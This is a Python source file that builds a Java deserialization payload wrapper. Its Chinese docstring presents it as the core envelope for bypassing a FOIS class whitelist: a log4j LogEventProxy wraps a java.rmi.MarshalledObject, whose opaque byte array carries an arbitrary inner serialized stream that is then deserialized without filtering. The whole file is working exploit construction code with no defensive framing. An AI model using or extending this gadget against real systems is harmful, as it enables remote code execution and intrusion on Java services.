# -*- coding: utf-8 -*-
"""envelope.py -- 绕过 FOIS 白名单的核心信封：

LogEventProxy（log4j 包，白名单放行）
  └─ MarshalledObject（白名单类，放行）
      └─ objBytes: byte[]（原语数组，内容不透明，放行）
          └─ 任意内层序列化流（由 MarshalledObject.get() 无过滤反序列化）

字段、serialVersionUID 与官方 2.24.3 序列化字节逐项核对过。
"""

from jser import (
    SC_SERIALIZABLE,
    SC_WRITE_METHOD,
    byte_array,
    i32,
    null,
    obj,
)


def marshalled_object(inner_bytes):
    return obj(
        "java.rmi.MarshalledObject",
        8988374069173025854,
        SC_SERIALIZABLE,
        [
            ("I", "hash", None),
            ("[", "locBytes", "[B"),
            ("[", "objBytes", "[B"),
        ],
        [i32(0), null(), byte_array(inner_bytes)],
    )


def log_event_proxy(inner_bytes):
    return obj(
        "org.apache.logging.log4j.core.impl.Log4jLogEvent$LogEventProxy",
        -8634075037355293699,
        SC_SERIALIZABLE | SC_WRITE_METHOD,
        [
            ("L", "marshalledMessage", "Ljava/rmi/MarshalledObject;"),
        ],
        [marshalled_object(inner_bytes)],
    )
